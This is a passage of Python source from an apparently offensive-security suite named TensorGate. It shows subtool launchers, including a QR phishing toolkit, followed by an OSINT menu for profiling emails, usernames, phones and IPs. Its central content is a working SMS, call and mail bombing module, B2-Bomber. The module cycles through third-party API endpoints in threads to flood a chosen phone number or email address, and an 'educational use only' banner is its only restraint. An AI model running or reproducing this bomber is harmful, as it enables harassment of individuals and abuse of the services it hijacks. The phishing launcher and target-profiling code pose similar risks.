        print(f"{R}[!] DroidOverwatch error: {e}{END}")
    finally:
        signal.signal(signal.SIGINT, old_handler)

    print(f"{G}[+] DroidOverwatch exited. Returning to TensorGate.{END}")
    input(f"{DIM}Press Enter to return to menu...{END}")

# =============================================================================
# NEW MODULE 7: QUISHSTRIKE LAUNCHER (ASCII/Unicode QR Phishing Toolkit)
# =============================================================================
def launch_quishstrike():
    """Launch QuishStrike (ASCII/Unicode QR phishing toolkit) as a subprocess."""
    if not os.path.isfile(QUISHSTRIKE_MAIN):
        print(f"{R}[!] QuishStrike not found at: {QUISHSTRIKE_MAIN}{END}")
        print(f"{Y}[i] Expected layout:{END}")
        print(f"    ~/tensorgate/QuishStrike/quishstrike.py")
        print(f"    ~/tensorgate/QuishStrike/templates/*.html")
        print(f"    ~/tensorgate/QuishStrike/config.json")
        input(f"{DIM}Press Enter...{END}")
        return

    # Sanity: remind about missing tunnel binaries (soft check, not blocking)
    if not shutil.which("tmole") and not shutil.which("ssh"):
        print(f"{Y}[!] Neither 'tmole' nor 'ssh' found in PATH.{END}")
        print(f"{Y}[i] QuishStrike will fall back to LAN-only URLs without them.{END}")
        confirm = input(f"{B}[?] Continue anyway? (y/n): {END}").strip().lower()
        if confirm != 'y':
            return

    print(f"{B}[*] Launching QuishStrike...{END}")
    print(f"{DIM}    Path: {QUISHSTRIKE_MAIN}{END}")
    time.sleep(0.5)

    # Ignore SIGINT in parent so Ctrl+C goes to the child
    old_handler = signal.getsignal(signal.SIGINT)
    signal.signal(signal.SIGINT, signal.SIG_IGN)
    try:
        # cwd=QuishStrike so all runtime files (captures.db, qr_*.png, etc.)
        # stay inside that folder.
        run_command(
            [sys.executable, QUISHSTRIKE_MAIN],
            cwd=QUISHSTRIKE_DIR,
            env=_subproject_env(),
            capture_output=False,
            check=False,
        )
    except FileNotFoundError as e:
        print(f"{R}[!] Failed to launch QuishStrike: {e}{END}")
    except Exception as e:
        print(f"{R}[!] QuishStrike error: {e}{END}")
    finally:
        signal.signal(signal.SIGINT, old_handler)

    print(f"{G}[+] QuishStrike exited. Returning to TensorGate.{END}")
    input(f"{DIM}Press Enter to return to menu...{END}")

# =============================================================================
# NEW MODULE 8: FORENSICWAVE LAUNCHER (Audio Forensic Analyzer)
# =============================================================================
def launch_forensicwave():
    """
    Launch ForensicWave as the invoking user, ensuring their conda/venv
    Python is used (root's Python lacks librosa etc.).
    """
    if not os.path.isfile(FORENSICWAVE_MAIN):
        print(f"{R}[!] ForensicWave not found at: {FORENSICWAVE_MAIN}{END}")
        print(f"{Y}[i] Expected layout:{END}")
        print(f"    ~/tensorgate/forensicwave/forensicwave.py")
        print(f"    ~/tensorgate/forensicwave/fwcore/*.py")
        print(f"    ~/tensorgate/forensicwave/config.json")
        input(f"{DIM}Press Enter...{END}")
        return

    sudo_user = os.environ.get("SUDO_USER")

    print(f"{B}[*] Launching ForensicWave...{END}")
    print(f"{DIM}    Path: {FORENSICWAVE_MAIN}{END}")
    if sudo_user:
        print(f"{DIM}    Running as user: {sudo_user} (their Python env){END}")
    time.sleep(0.5)

    old_handler = signal.getsignal(signal.SIGINT)
    signal.signal(signal.SIGINT, signal.SIG_IGN)
    try:
        if sudo_user:
            # Build a small bash script that:
            #   1. Sources the user's conda init (probe common paths)
            #   2. Activates the base env
            #   3. Reports the python3 it will use
            #   4. Runs ForensicWave
            #
            # We do NOT use `bash -lc` because most .bashrc files bail out
            # for non-interactive shells, skipping the conda init block.
            conda_inits = [
                f"/home/{sudo_user}/miniconda3/etc/profile.d/conda.sh",
                f"/home/{sudo_user}/anaconda3/etc/profile.d/conda.sh",
                f"/home/{sudo_user}/miniforge3/etc/profile.d/conda.sh",
                f"/home/{sudo_user}/mambaforge/etc/profile.d/conda.sh",
                f"/home/{sudo_user}/miniconda/etc/profile.d/conda.sh",
                "/opt/conda/etc/profile.d/conda.sh",
            ]
            lines = ["set -e"]
            # Try each conda init; the first that exists wins.
            lines.append("CONDA_ACTIVATED=0")
            for cp in conda_inits:
                lines.append(f'if [ -f "{cp}" ] && [ "$CONDA_ACTIVATED" = "0" ]; then')
                lines.append(f'    . "{cp}"')
                lines.append(f'    conda activate base 2>/dev/null || true')
                lines.append(f'    CONDA_ACTIVATED=1')
                lines.append(f'fi')
            # sudo -u resets the environment, so export the TensorGate
            # marker inside the child shell rather than relying on inheritance.
            lines.append("export TENSORGATE_LAUNCHED=1")
            if current_case_id:
                lines.append(f"export TENSORGATE_CASE_ID={shlex.quote(current_case_id)}")
            lines.append(f'cd {shlex.quote(FORENSICWAVE_DIR)}')
            # Diagnostic line — visible in ForensicWave's output on launch
            lines.append(r'echo "[ForensicWave] python3 -> $(command -v python3)" 1>&2')
            lines.append(f"exec python3 {shlex.quote(FORENSICWAVE_MAIN)} --interactive")
            inner = "\n".join(lines)

            run_command(
                ["sudo", "-u", sudo_user, "-H", "bash", "-c", inner],
                capture_output=False,
                check=False,
            )
        else:
            # Not under sudo → sys.executable is already the right Python.
            run_command(
                [sys.executable, FORENSICWAVE_MAIN, "--interactive"],
                cwd=FORENSICWAVE_DIR,
                env=_subproject_env(),
                capture_output=False,
                check=False,
            )
    except FileNotFoundError as e:
        print(f"{R}[!] Failed to launch ForensicWave: {e}{END}")
    except Exception as e:
        print(f"{R}[!] ForensicWave error: {e}{END}")
    finally:
        signal.signal(signal.SIGINT, old_handler)

    print(f"{G}[+] ForensicWave exited. Returning to TensorGate.{END}")
    input(f"{DIM}Press Enter to return to menu...{END}")

# =============================================================================
# NEW MODULE 9: NOVAMEND LAUNCHER (Data Recovery)
# =============================================================================
def launch_novamend():
    """Launch NovaMend (TensorGate data-recovery module) as a subprocess."""
    if not os.path.isfile(NOVAMEND_MAIN):
        print(f"{R}[!] NovaMend not found at: {NOVAMEND_MAIN}{END}")
        print(f"{Y}[i] Expected layout:{END}")
        print(f"    ~/tensorgate/NovaMend/novamend.py")
        input(f"{DIM}Press Enter...{END}")
        return

    print(f"{B}[*] Launching NovaMend...{END}")
    print(f"{DIM}    Path: {NOVAMEND_MAIN}{END}")
    time.sleep(0.5)

    old_handler = signal.getsignal(signal.SIGINT)
    signal.signal(signal.SIGINT, signal.SIG_IGN)
    try:
        run_command(
            [sys.executable, NOVAMEND_MAIN],
            cwd=NOVAMEND_DIR,
            env=_subproject_env(),
            capture_output=False,
            check=False,
        )
    except FileNotFoundError as e:
        print(f"{R}[!] Failed to launch NovaMend: {e}{END}")
    except Exception as e:
        print(f"{R}[!] NovaMend error: {e}{END}")
    finally:
        signal.signal(signal.SIGINT, old_handler)

    print(f"{G}[+] NovaMend exited. Returning to TensorGate.{END}")
    input(f"{DIM}Press Enter to return to menu...{END}")

# =============================================================================
# MEMQUARRY LAUNCHER (Volatile Memory Forensics)
# =============================================================================
def launch_myth():
    """Launch MYTH (YARA-based malware analysis) as a subprocess."""
    if not os.path.isfile(MYTH_MAIN):
        print(f"{R}[!] MYTH not found at: {MYTH_MAIN}{END}")
        print(f"    ~/tensorgate/MYTH/myth.py")
        input(f"{DIM}Press Enter...{END}")
        return
    print(f"{M}[*] Launching MYTH — Malware Yielding Threat Heuristics...{END}")
    try:
        myth_env = _subproject_env()

        run_command(
            [sys.executable, MYTH_MAIN],
            cwd=MYTH_DIR,
            env=myth_env,
            capture_output=False,
            check=False,
        )
    except KeyboardInterrupt:
        print(f"\n{Y}[!] MYTH interrupted.{END}")
    except Exception as e:
        print(f"{R}[!] Failed to launch MYTH: {e}{END}")
    print(f"{G}[+] MYTH exited. Returning to TensorGate.{END}")
    input(f"{DIM}Press Enter to return to menu...{END}")

def launch_entitysieve():
    """Launch EntitySieve (Bulk Extractor forensic entity extraction) as a subprocess."""
    if not os.path.isfile(ENTITYSIEVE_MAIN):
        print(f"{R}[!] EntitySieve not found at: {ENTITYSIEVE_MAIN}{END}")
        print(f"{Y}[i] Expected layout:{END}")
        print(f"    ~/tensorgate/EntitySieve/entitysieve.py")
        input(f"{DIM}Press Enter...{END}")
        return

    print(f"{C}[*] Launching EntitySieve — Bulk Entity Extraction...{END}")
    print(f"{DIM}    Path: {ENTITYSIEVE_MAIN}{END}")
    time.sleep(0.5)

    old_handler = signal.getsignal(signal.SIGINT)
    signal.signal(signal.SIGINT, signal.SIG_IGN)
    try:
        entitysieve_env = _subproject_env()
        run_command(
            [sys.executable, ENTITYSIEVE_MAIN],
            cwd=ENTITYSIEVE_DIR,
            env=entitysieve_env,
            capture_output=False,
            check=False,
        )
    except FileNotFoundError as e:
        print(f"{R}[!] Failed to launch EntitySieve: {e}{END}")
    except Exception as e:
        print(f"{R}[!] EntitySieve error: {e}{END}")
    finally:
        signal.signal(signal.SIGINT, old_handler)

    print(f"{G}[+] EntitySieve exited. Returning to TensorGate.{END}")
    input(f"{DIM}Press Enter to return to menu...{END}")

def launch_memquarry():
    """Launch MemQuarry (volatile memory acquisition and analysis) as a subprocess."""
    if not os.path.isfile(MEMQUARRY_MAIN):
        print(f"{R}[!] MemQuarry not found at: {MEMQUARRY_MAIN}{END}")
        print(f"{Y}[i] Expected layout:{END}")
        print(f"    ~/tensorgate/MemQuarry/memquarry.py")
        input(f"{DIM}Press Enter...{END}")
        return

    print(f"{C}[*] Launching MemQuarry...{END}")
    print(f"{DIM}    Path: {MEMQUARRY_MAIN}{END}")
    time.sleep(0.5)

    old_handler = signal.getsignal(signal.SIGINT)
    signal.signal(signal.SIGINT, signal.SIG_IGN)
    try:
        memquarry_env = _subproject_env()

        run_command(
            [sys.executable, MEMQUARRY_MAIN],
            cwd=MEMQUARRY_DIR,
            env=memquarry_env,
            capture_output=False,
            check=False,
        )
    except FileNotFoundError as e:
        print(f"{R}[!] Failed to launch MemQuarry: {e}{END}")
    except Exception as e:
        print(f"{R}[!] MemQuarry error: {e}{END}")
    finally:
        signal.signal(signal.SIGINT, old_handler)

    print(f"{G}[+] MemQuarry exited. Returning to TensorGate.{END}")
    input(f"{DIM}Press Enter to return to menu...{END}")

# =============================================================================
# B2-BOMBER
# =============================================================================
class APIProvider:
    api_providers = []
    delay = 0
    status = True
    def __init__(self, cc, target, mode, delay=0):
        try:
            with open(APIDATA_PATH, 'r') as f:
                PROVIDERS = json.load(f)
        except Exception as e:
            raise RuntimeError(f"Could not load apidata.json: {e}")
        self.config = None
        self.cc = cc
        self.target = target
        self.mode = mode
        self.index = 0
        self.lock = threading.Lock()
        self.api_version = PROVIDERS.get("version", "2")
        APIProvider.delay = delay
        providers = PROVIDERS.get(mode.lower(), {})
        APIProvider.api_providers = providers.get(cc, [])
        if len(APIProvider.api_providers) < 10:
            APIProvider.api_providers += providers.get("multi", [])
    def format(self):
        config_dump = json.dumps(self.config)
        config_dump = config_dump.replace("{target}", self.target).replace("{cc}", self.cc)
        self.config = json.loads(config_dump)
    def select_api(self):
        try:
            if len(APIProvider.api_providers) == 0:
                raise IndexError
            self.index += 1
            if self.index >= len(APIProvider.api_providers):
                self.index = 0
        except IndexError:
            self.index = -1
            return
        self.config = APIProvider.api_providers[self.index]
        perma_headers = {"User-Agent": "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:72.0) Gecko/20100101 Firefox/72.0"}
        if "headers" in self.config:
            self.config["headers"].update(perma_headers)
        else:
            self.config["headers"] = perma_headers
        self.format()
    def remove(self):
        try:
            del APIProvider.api_providers[self.index]
            return True
        except:
            return False
    def request(self):
        self.select_api()
        if not self.config or self.index == -1:
            return None
        identifier = self.config.pop("identifier", "").lower()
        self.config.pop('name', None)
        self.config['timeout'] = 30
        response = requests.request(**self.config)
        return identifier in response.text.lower()
    def hit(self):
        try:
            if not APIProvider.status:
                return False
            time.sleep(APIProvider.delay)
            self.lock.acquire()
            response = self.request()
            if response is False:
                self.remove()
            elif response is None:
                APIProvider.status = False
            return response
        except:
            return False
        finally:
            try: self.lock.release()
            except: pass

TBOMB_ISDCODES = {}
TBOMB_AVAILABLE = False
try:
    with open(ISDCODES_PATH, 'r') as f:
        TBOMB_ISDCODES = json.load(f).get("isdcodes", {})
    if os.path.isfile(APIDATA_PATH):
        TBOMB_AVAILABLE = True
    else:
        print(f"{Y}[!] B2-Bomber: apidata.json missing in {TBOMB_DIR}{END}")
except Exception as e:
    print(f"{Y}[!] B2-Bomber init error: {e}{END}")


def build_module_registry() -> ModuleRegistry:
    """Build the registry for TensorGate's existing external modules."""
    registry = ModuleRegistry()

    registry.register(
        ModuleSpec(
            key="k",
            name="DARKVECTOR",
            handler=launch_darkvector,
            description="Android pentesting suite",
        )
    )

    registry.register(
        ModuleSpec(
            key="a",
            name="DroidOverwatch",
            handler=launch_droidoverwatch,
            description="Android device management suite",
        )
    )

    registry.register(
        ModuleSpec(
            key="q",
            name="QuishStrike",
            handler=launch_quishstrike,
            description="ASCII/Unicode QR phishing toolkit",
        )
    )

    registry.register(
        ModuleSpec(
            key="f",
            name="ForensicWave",
            handler=launch_forensicwave,
            description="Audio forensic analyzer",
        )
    )

    registry.register(
        ModuleSpec(
            key="r",
            name="NovaMend",
            handler=launch_novamend,
            description="Data recovery module",
        )
    )

    registry.register(
        ModuleSpec(
            key="l",
            name="MemQuarry",
            handler=launch_memquarry,
            description="Volatile memory forensics",
        )
    )

    registry.register(
        ModuleSpec(
            key="y",
            name="MYTH",
            handler=launch_myth,
            description="Malware analysis with YARA",
        )
    )

    registry.register(
        ModuleSpec(
            key="e",
            name="EntitySieve",
            handler=launch_entitysieve,
            description="Bulk entity extraction",
        )
    )

    return registry


MODULE_REGISTRY = build_module_registry()

def b2_banner():
    print(f"""
{R}╔══════════════════════════════════════════════════════════════════════════════╗
║  {B}💥 B2-BOMBER{END}{R}                                                                ║
║  {DIM}Native SMS / Call / Mail bombing toolkit (TBomb engine){END}{R}                     ║
╠══════════════════════════════════════════════════════════════════════════════╣{END}
{Y}[1]{END}  SMS Bomber
{Y}[2]{END}  Call Bomber
{Y}[3]{END}  Mail Bomber
{Y}[4]{END}  View Bombing History
{R}[0]{END}  Back to Main Menu
{R}╚══════════════════════════════════════════════════════════════════════════════╝{END}
{R}[!] EDUCATIONAL USE ONLY – only target numbers/emails you own.{END}
""")

def b2_bomber_menu():
    if not TBOMB_AVAILABLE:
        print(f"{R}[!] B2-Bomber unavailable.{END}")
        print(f"{Y}[!] Copy apidata.json and isdcodes.json into {TBOMB_DIR}{END}")
        input(f"{DIM}Press Enter...{END}")
        return
    while True:
        run_command(
            ["clear"],
            capture_output=False,
            check=False,
        )
        b2_banner()
        choice = input(f"{B}>> {END}").strip()
        if choice == '0': break
        elif choice == '1': b2_run_bomber("sms")
        elif choice == '2': b2_run_bomber("call")
        elif choice == '3': b2_run_bomber("mail")
        elif choice == '4': b2_view_bomber_log()
        else:
            print(f"{R}[!] Invalid choice.{END}"); time.sleep(1)

def b2_get_phone_target():
    while True:
        cc = re.sub(r'\D', '', input(f"{B}[?] Country code (without +): {END}").strip())
        if not cc or cc not in TBOMB_ISDCODES:
            print(f"{R}[!] Invalid country code.{END}"); continue
        break
    while True:
        target = re.sub(r'\D', '', input(f"{B}[?] Target number (without country code): {END}").strip())
        if not (6 < len(target) < 12):
            print(f"{R}[!] Invalid length.{END}"); continue
        break
    return cc, target

def b2_get_mail_target():
    mail_re = re.compile(r'^[a-z0-9]+[\._]?[a-z0-9]+[@]\w+[.]\w{2,4}$', re.I)
    while True:
        target = input(f"{B}[?] Target email: {END}").strip()
        if not mail_re.match(target):
            print(f"{R}[!] Invalid email.{END}"); continue
        return target

def b2_run_bomber(mode: str):
    mode = mode.lower()
    max_limit = {"sms": 500, "call": 15, "mail": 200}
    limit = max_limit.get(mode, 100)
    print(f"\n{B}═══ B2-Bomber › {mode.upper()} mode ═══{END}\n")
    if mode in ("sms", "call"):
        cc, target = b2_get_phone_target()
        if cc != "91" and mode == "sms": limit = 100
    else:
        target = b2_get_mail_target(); cc = ""
    try:
        count = int(input(f"{B}[?] Number of {mode.upper()} to send (max {limit}): {END}").strip())
        if count <= 0: raise ValueError
        if count > limit:
            print(f"{Y}[!] Capping to {limit}.{END}"); count = limit
        delay = float(input(f"{B}[?] Delay (seconds, e.g. 0.5): {END}").strip() or "0")
        recommended = max(1, count // 10)
        threads = int(input(f"{B}[?] Threads (recommended {recommended}): {END}").strip() or str(recommended))
        if threads <= 0: threads = recommended
        if delay < 0: delay = 0
    except (ValueError, KeyboardInterrupt):
        print(f"{R}[!] Invalid input. Cancelled.{END}")
        input(f"{DIM}Press Enter...{END}"); return
    try:
        api = APIProvider(cc, target, mode, delay=delay)
    except Exception as e:
        print(f"{R}[!] Provider init failed: {e}{END}")
        input(f"{DIM}Press Enter...{END}"); return
    if len(APIProvider.api_providers) == 0:
        print(f"{R}[!] No APIs available.{END}")
        input(f"{DIM}Press Enter...{END}"); return
    print(f"{G}[+] Provider loaded: {len(APIProvider.api_providers)} endpoints{END}")
    print(f"{G}[+] Target: {cc} {target} | Count: {count} | Delay: {delay}s | Threads: {threads}{END}")
    print(f"{Y}[!] Press [Enter] to stop.{END}\n")
    time.sleep(1)
    notify(f"💥 *B2-Bomber started*\nMode: `{mode.upper()}`\nTarget: `{cc} {target}`", "B2-Bomber Started", "boom")
    success, failed = 0, 0
    status = "completed"
    stopped_by_user = False
    old_term = None
    try:
        import termios, tty
        old_term = termios.tcgetattr(sys.stdin)
        tty.setcbreak(sys.stdin.fileno())
    except:
        old_term = None
    def render():
        done = success + failed
        filled = int((done / count) * 40) if count else 0
        bar = "█" * filled + "░" * (40 - filled)
        sys.stdout.write(f"\r{G}✔ {success:>4}{END}  {R}✘ {failed:>4}{END}  [{C}{bar}{END}]  {done}/{count}   {DIM}[Enter] to stop{END}")
        sys.stdout.flush()
    executor = ThreadPoolExecutor(max_workers=threads)
    try:
        while success < count:
            futures = [executor.submit(api.hit) for _ in range(count - success)]
            for f in as_completed(futures):
                if select.select([sys.stdin], [], [], 0)[0]:
                    try: sys.stdin.read(1)
                    except: pass
                    stopped_by_user = True; status = "interrupted"; break
                try: r = f.result()
                except: r = False
                if r is None:
                    print(f"\n{Y}[!] API limit reached.{END}")
                    status = "limit_reached"; break
                if r: success += 1
                else: failed += 1
                render()
            if stopped_by_user or status == "limit_reached": break
    except KeyboardInterrupt:
        status = "interrupted"; stopped_by_user = True
    finally:
        try: executor.shutdown(wait=False, cancel_futures=True)
        except TypeError: executor.shutdown(wait=False)
        if old_term is not None:
            try:
                import termios
                termios.tcsetattr(sys.stdin, termios.TCSADRAIN, old_term)
            except: pass
    print()
    if stopped_by_user: print(f"{Y}[!] Stopped by user.{END}")
    elif status == "limit_reached": print(f"{Y}[!] APIs exhausted.{END}")
    else: print(f"{G}[+] Done.{END}")
    print(f"    Sent: {success + failed} | ✔ {success} | ✘ {failed}")
    log_bomber_run(mode, cc, target, count, delay, threads, success, failed, status)
    notify(f"{'🛑' if stopped_by_user else '✅'} *B2-Bomber*\nSent: `{success+failed}` | ✔ `{success}` ✘ `{failed}`",
           "B2-Bomber Done", "white_check_mark")
    input(f"\n{DIM}Press Enter to return...{END}")

def b2_view_bomber_log():
    print(f"\n{B}📜 B2-Bomber History:{END}\n{'─'*70}")
    try:
        c = db_conn.cursor()
        c.execute("""SELECT timestamp, mode, country_code, target, count, success, failed, status
                     FROM bomber_runs ORDER BY id DESC LIMIT 20""")
        rows = c.fetchall()
        if not rows:
            print(f"{Y}No runs logged.{END}")
        else:
            for ts, mode, cc, tgt, cnt, ok, fail, st in rows:
                sc = G if st == "completed" else (Y if st == "interrupted" else R)
                print(f"{DIM}{ts}{END}  {B}{mode.upper():<5}{END}  {cc} {tgt:<16}  ✔ {ok:<4} ✘ {fail:<4}  {sc}{st}{END}")
    except Exception as e:
        print(f"{R}Error: {e}{END}")
    print(f"{'─'*70}\n")
    input(f"{DIM}Press Enter...{END}")

# =============================================================================
# OSINT TOOLKIT
# =============================================================================
def osint_menu():
    while True:
        print(f"""
{C}╔══════════════════════════════════════════════════════════════════════════════╗
║  {B}📡 OSINT TOOLKIT{END}                                                            ║
{C}╠══════════════════════════════════════════════════════════════════════════════╣
║  {Y}[1]{END}  Email OSINT                                                            ║
║  {Y}[2]{END}  Username OSINT (sherlock)                                              ║
║  {Y}[3]{END}  Phone Number OSINT                                                     ║
║  {Y}[4]{END}  IP Address OSINT                                                       ║
║  {Y}[5]{END}  Image Metadata OSINT                                                   ║
║  {Y}[6]{END}  Website OSINT                                                          ║
║  {Y}[7]{END}  Full Domain Sweep                                                      ║
║  {Y}[8]{END}  Run SpiderFoot Full Scan                                               ║
║  {R}[0]{END}  Back to Main Menu                                                      ║
{C}╚══════════════════════════════════════════════════════════════════════════════╝
""")
        choice = input(f"{B}>> {END}").strip()
        if choice == '0': break
        elif choice == '1':
            osint_email(input(f"{B}[?] Email: {END}").strip())
        elif choice == '2':
            osint_username(input(f"{B}[?] Username: {END}").strip())
        elif choice == '3':
            osint_phone(input(f"{B}[?] Phone (with country code): {END}").strip())
        elif choice == '4':
            osint_ip(input(f"{B}[?] IP: {END}").strip())
        elif choice == '5':
            osint_image(input(f"{B}[?] Image path: {END}").strip())
        elif choice == '6':
            osint_website(input(f"{B}[?] Domain: {END}").strip())
        elif choice == '7':
            osint_full_sweep(input(f"{B}[?] Domain: {END}").strip())
        elif choice == '8':
            osint_spiderfoot(input(f"{B}[?] Target: {END}").strip())
        else:
            print(f"{R}[!] Invalid.{END}"); time.sleep(1)

def osint_email(email: str):
    print(f"{B}[*] Email OSINT: {email}{END}")
    results = {}
    domain = email.split('@')[-1].lower()
    if domain in PUBLIC_DOMAINS:
        results["theHarvester"] = "Skipped (public domain)"
    else:
        try:
            r = run_command(
                ["theHarvester", "-d", domain, "-b", "google", "-l", "20"],
                capture_output=True,
                timeout=300,
            )
            results["theHarvester"] = r.stdout[:1000]
            log_osint(email, "email", "theHarvester", r.stdout)
        except Exception as e:
            results["theHarvester"] = f"Error: {e}"
    if shutil.which("holehe"):
        try:
            r = run_command(
                ["holehe", email],
                capture_output=True,
                timeout=60,
            )
            ansi = re.compile(r'\x1B(?:[@-Z\\-_]|\[[0-?]*[ -/]*[@-~])')
            results["holehe"] = ansi.sub('', r.stdout)
            log_osint(email, "email", "holehe", results["holehe"])
        except Exception as e:
            results["holehe"] = f"Error: {e}"
    else:
        results["holehe"] = "not installed"
    breaches = list(set(check_breach_xposed(email) + (check_breach_hackmyip(email) or {}).get("services", [])))
    if breaches:
        results["breaches"] = ", ".join(breaches)
        notify_osint_breach(email, breaches)
    else:
        results["breaches"] = "None"
    print(f"\n{G}[+] Results:{END}\n{'─'*50}")
    for k, v in results.items():
        print(f"{k}: {str(v)[:300]}")
    print(f"{'─'*50}")
    input(f"{DIM}Press Enter...{END}")

def osint_username(username: str):
    print(f"{B}[*] Sherlock: {username}{END}")
    try:
        r = run_command(
            ["sherlock", "--timeout", "5", "--print-found", username],
            capture_output=True,
            timeout=300,
        )
        log_osint(username, "username", "sherlock", r.stdout)
        print(r.stdout)
    except Exception as e:
        print(f"{R}[!] Error: {e}{END}")
    input(f"{DIM}Press Enter...{END}")

def osint_phone(phone: str):
    print(f"{B}[*] Phone OSINT: {phone}{END}")
    results = {}
    if shutil.which("phoneinfoga"):
        try:
            r = run_command(
                ["phoneinfoga", "scan", "-n", phone],
                capture_output=True,
                timeout=30,
            )
            parsed = {}
            for line in r.stdout.split('\n'):
                for k in ["Local:", "E164:", "International:", "Country:"]:
                    if line.startswith(k):
                        parsed[k[:-1].lower()] = line.split(":", 1)[1].strip()
            results["phoneinfoga"] = parsed
        except Exception as e:
            results["phoneinfoga"] = f"Error: {e}"
    api_key = CONFIG.get("apis", {}).get("numverify", "")
    if api_key:
        try:
            r = requests.get(f"http://apilayer.net/api/validate?access_key={api_key}&number={phone.lstrip('+')}", timeout=10)
            if r.status_code == 200: results["numverify"] = r.json()
        except: pass
    nk = CONFIG.get("apis", {}).get("neutrino", "")
    nu = CONFIG.get("apis", {}).get("neutrino_user_id", "")
    if nk and nu:
        try:
            r = requests.get("https://neutrinoapi.net/phone-validate",
                             params={"number": phone.lstrip('+'), "api-key": nk, "user-id": nu}, timeout=10)
            if r.status_code == 200: results["neutrino"] = r.json()
        except: pass
    print(f"\n{G}[+] Results:{END}\n{'─'*50}")
    if isinstance(results.get("phoneinfoga"), dict):
        print(f"PhoneInfoga: {results['phoneinfoga']}")
    if isinstance(results.get("numverify"), dict):
        n = results["numverify"]
        print(f"numverify: {n.get('carrier') or 'N/A'} | {n.get('country_name')} | valid={n.get('valid')}")
    if isinstance(results.get("neutrino"), dict):
        n = results["neutrino"]
        print(f"Neutrino: {n.get('prefix-network') or 'N/A'} | {n.get('country')} | valid={n.get('valid')}")
    print(f"{'─'*50}")
    input(f"{DIM}Press Enter...{END}")

def osint_ip(ip: str):
    """
    Enhanced IP OSINT — inspired by GhostTR (ipwho.is), enriched with
    ipinfo.io and Shodan. Handles public and private IPs gracefully.
    """
    print(f"{B}[*] IP OSINT: {ip}{END}")

    # ── Private / loopback short-circuit ────────────────────────────────
    private_prefixes = ("10.", "192.168.", "127.", "169.254.")
    octets = ip.split(".")
    is_private = (
        ip.startswith(private_prefixes)
        or (len(octets) == 4 and octets[0] == "172" and 16 <= int(octets[1] or 0) <= 31)
    )
    if is_private:
        print(f"{Y}[!] {ip} is a private/local address — no public data available.{END}")
        input(f"{DIM}Press Enter...{END}")
        return

    results = {}

    # ── Primary source: ipwho.is (GhostTR engine — no API key) ─────────
    with console_status_or_pass(f"{C}[*] Querying ipwho.is...{END}"):
        try:
            r = requests.get(f"http://ipwho.is/{ip}", timeout=15)
            if r.status_code == 200:
                j = r.json()
                if j.get("success", True) and "country" in j:
                    results["ipwho"] = j
                else:
                    print(f"{Y}[!] ipwho.is rejected the query: {j.get('message','unknown')}{END}")
            else:
                print(f"{Y}[!] ipwho.is HTTP {r.status_code}{END}")
        except Exception as e:
            print(f"{R}[!] ipwho.is failed: {e}{END}")

    # ── Enrichment: ipinfo.io (needs API key from config) ───────────────
    api_key = CONFIG.get("apis", {}).get("ipinfo", "")
    if api_key:
        try:
            r = requests.get(f"https://ipinfo.io/{ip}/json?token={api_key}", timeout=10)
            if r.status_code == 200:
                results["ipinfo"] = r.json()
        except Exception:
            pass

    # ── Enrichment: Shodan (needs API key from config) ──────────────────
    api_key = CONFIG.get("apis", {}).get("shodan", "")
    if api_key:
        try:
            import shodan
            api = shodan.Shodan(api_key)
            results["shodan"] = api.host(ip)
        except Exception as e:
            results["shodan"] = f"Error: {e}"

    # ── Enrichment: local WHOIS lookup ──────────────────────────────────
    if shutil.which("whois"):
        try:
            r = run_command(
                ["whois", ip],
                capture_output=True,
                timeout=15,
            )
            whois_lines = []
            for line in (r.stdout or "").splitlines():
                low = line.lower()
                if any(k in low for k in ("netname:", "orgname:", "org-name:",
                                          "country:", "descr:", "abuse-mailbox:")):
                    whois_lines.append(line.strip())
            if whois_lines:
                results["whois"] = whois_lines[:8]
        except Exception:
            pass

    # ── Render ──────────────────────────────────────────────────────────
    print()
    print(f"{C}╔══════════════════════════════════════════════════════════════════════════╗")
    print(f"║  {B}🌐 IP INTELLIGENCE REPORT{END}{C}                                                 ║")
    print(f"╠══════════════════════════════════════════════════════════════════════════╣{END}")

    j = results.get("ipwho", {})
    if j:
        flag = (j.get("flag") or {}).get("emoji", "")
        print(f"  {Y}IP Address    :{END} {j.get('ip', ip)}")
        print(f"  {Y}Type          :{END} {j.get('type', '?')}")
        print(f"  {Y}Continent     :{END} {j.get('continent', '?')} ({j.get('continent_code','?')})")
        print(f"  {Y}Country       :{END} {flag}  {j.get('country', '?')} ({j.get('country_code','?')})")
        print(f"  {Y}Region        :{END} {j.get('region', '?')} ({j.get('region_code','?')})")
        print(f"  {Y}City          :{END} {j.get('city', '?')}")
        print(f"  {Y}Postal Code   :{END} {j.get('postal', '?')}")
        print(f"  {Y}Capital       :{END} {j.get('capital', '?')}")
        print(f"  {Y}Calling Code  :{END} +{j.get('calling_code', '?')}")
        print(f"  {Y}EU Member     :{END} {'Yes' if j.get('is_eu') else 'No'}")
        lat = j.get("latitude"); lon = j.get("longitude")
        if lat is not None and lon is not None:
            print(f"  {Y}Coordinates   :{END} {lat}, {lon}")
            print(f"  {Y}Google Maps   :{END} {C}https://www.google.com/maps/@{lat},{lon},8z{END}")
        borders = j.get("borders")
        if borders:
            print(f"  {Y}Borders       :{END} {borders}")

        conn = j.get("connection", {}) or {}
        print(f"  {C}── Connection ─────────────────────────────────────────────────{END}")
        print(f"  {Y}ASN           :{END} {conn.get('asn', '?')}")
        print(f"  {Y}ISP           :{END} {conn.get('isp', '?')}")
        print(f"  {Y}Organization  :{END} {conn.get('org', '?')}")
        print(f"  {Y}Domain        :{END} {conn.get('domain', '?')}")

        tz = j.get("timezone", {}) or {}
        print(f"  {C}── Timezone ───────────────────────────────────────────────────{END}")
        print(f"  {Y}TZ ID         :{END} {tz.get('id', '?')}")
        print(f"  {Y}Abbreviation  :{END} {tz.get('abbr', '?')}")
        print(f"  {Y}UTC Offset    :{END} {tz.get('utc', '?')}")
        print(f"  {Y}DST Active    :{END} {'Yes' if tz.get('is_dst') else 'No'}")
        print(f"  {Y}Local Time    :{END} {tz.get('current_time', '?')}")
    else:
        print(f"  {R}No data from ipwho.is{END}")

    # ── ipinfo enrichment ───────────────────────────────────────────────
    ii = results.get("ipinfo")
    if isinstance(ii, dict):
        print(f"  {C}── ipinfo.io ──────────────────────────────────────────────────{END}")
        if ii.get("org"):
            print(f"  {Y}Org/AS        :{END} {ii.get('org')}")
        if ii.get("hostname"):
            print(f"  {Y}Reverse DNS   :{END} {ii.get('hostname')}")
        if ii.get("timezone"):
            print(f"  {Y}Timezone      :{END} {ii.get('timezone')}")

    # ── Shodan enrichment ───────────────────────────────────────────────
    sh = results.get("shodan")
    if isinstance(sh, dict):
